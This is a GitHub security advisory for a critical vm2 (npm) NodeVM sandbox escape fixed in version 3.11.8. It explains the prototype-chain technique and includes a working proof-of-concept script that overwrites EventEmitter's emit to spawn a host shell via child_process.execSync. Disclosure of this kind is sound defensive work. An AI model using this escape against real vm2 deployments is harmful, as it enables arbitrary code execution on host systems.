---
id: "ghsa-88hf-g992-jg85"
title: "GHSA-88hf-g992-jg85: vm2: Sandbox Escape (NodeVM)"
aliases:
  - "GHSA-88hf-g992-jg85"
  - "CVE-2026-92955"
order: 79738994
ghsa:
  id: "GHSA-88hf-g992-jg85"
  severity: "CRITICAL"
  published: "2026-10-05T22:47:09Z"
  modified: "2026-10-05T22:47:09Z"
  ecosystems:
    - "npm"
  packages:
    - "vm2"
  cwes:
    - "CWE-913"
---

# GHSA-88hf-g992-jg85: vm2: Sandbox Escape (NodeVM)

| Field | Value |
| --- | --- |
| Advisory | GHSA-88hf-g992-jg85 |
| Aliases | CVE-2026-92955 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H` |
| Weaknesses | [CWE-913](https://cwe.mitre.org/data/definitions/913.html) |
| Published | 2026-10-05T22:47:09Z |
| Modified | 2026-10-05T22:47:09Z |
| Reviewed by GitHub | 2026-10-05T22:47:09Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | vm2 | introduced 0, fixed 3.11.8 | \<= 3.11.7 |

## Details

#### Summary

It being possible to obtain the host `__proto__` getter/setter, has been used in many reports:

- https://github.com/patriksimek/vm2/security/advisories/GHSA-vwrp-x96c-mhwq
- https://github.com/patriksimek/vm2/security/advisories/GHSA-v6mx-mf47-r5wg
- https://github.com/patriksimek/vm2/security/advisories/GHSA-grj5-jjm8-h35p
- https://github.com/patriksimek/vm2/security/advisories/GHSA-47x8-96vw-5wg6

Yet it was never patched...

---

This can, still, be used to escape the sandbox, one example (I'm sure there's other ways as well), is via `console._stdout`/`console._stderr` (`NodeVM` with `console: 'inherit'`, which is the default)

#### Details

The prototype chain for `console._stdout`/`console._stderr` is:

```
_stdout / _stderr
-> WriteStream (TTY only)
-> Socket
-> Duplex
-> Readable
-> Stream
-> EventEmitter
```

`process` is an `EventEmitter`, and nothing stops us from writing things to `EventEmmiter.prototype`

By overwriting `EventEmmiter.prototype.emit` with a function, and making `process` emit an event (e.g. `exit`, `unhandledRejection` etc.), we can execute code with `this` being `process`.

This also bypasses `--disallow-code-generation-from-strings`, which blocks the "usual" escape of obtaining the host function constructor.

#### PoC

```js
const { NodeVM } = require("vm2");

code = `
const gP = Buffer.call.call(__lookupGetter__,67,'__proto__');

// vm __proto__ getter
console.log(__lookupGetter__.call(0,'__proto__').call(console._stderr)); // [Object: null prototype] {}

// host __proto__ getter
console.log(gP.call(console._stderr)); // Socket { [...] }

let p = console._stdout;
while (p.pipe) {
	console.log(p.constructor.name);
	p = gP.call(p);
};

p.emit = function(){
	console.log(this+[]);
	this.getBuiltinModule("child_process").execSync("sh",{stdio:"inherit"})
}
`;

const vm = new NodeVM();
vm.run(code);
```

## References

- WEB: <https://github.com/patriksimek/vm2/security/advisories/GHSA-88hf-g992-jg85>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-92955>
- WEB: <https://github.com/patriksimek/vm2/commit/22a43704c04b66823b4064b8a16fe1ad54ad0290>
- PACKAGE: <https://github.com/patriksimek/vm2>
- WEB: <https://github.com/patriksimek/vm2/blob/v3.11.7/lib/bridge.js#L1963-L1989>
- WEB: <https://github.com/patriksimek/vm2/blob/v3.11.7/lib/setup-node-sandbox.js#L437-L440>
- WEB: <https://github.com/patriksimek/vm2/releases/tag/v3.11.8>
- WEB: <https://www.vulncheck.com/advisories/vm2-before-3.11.8-sandbox-escape-via-nodevm>
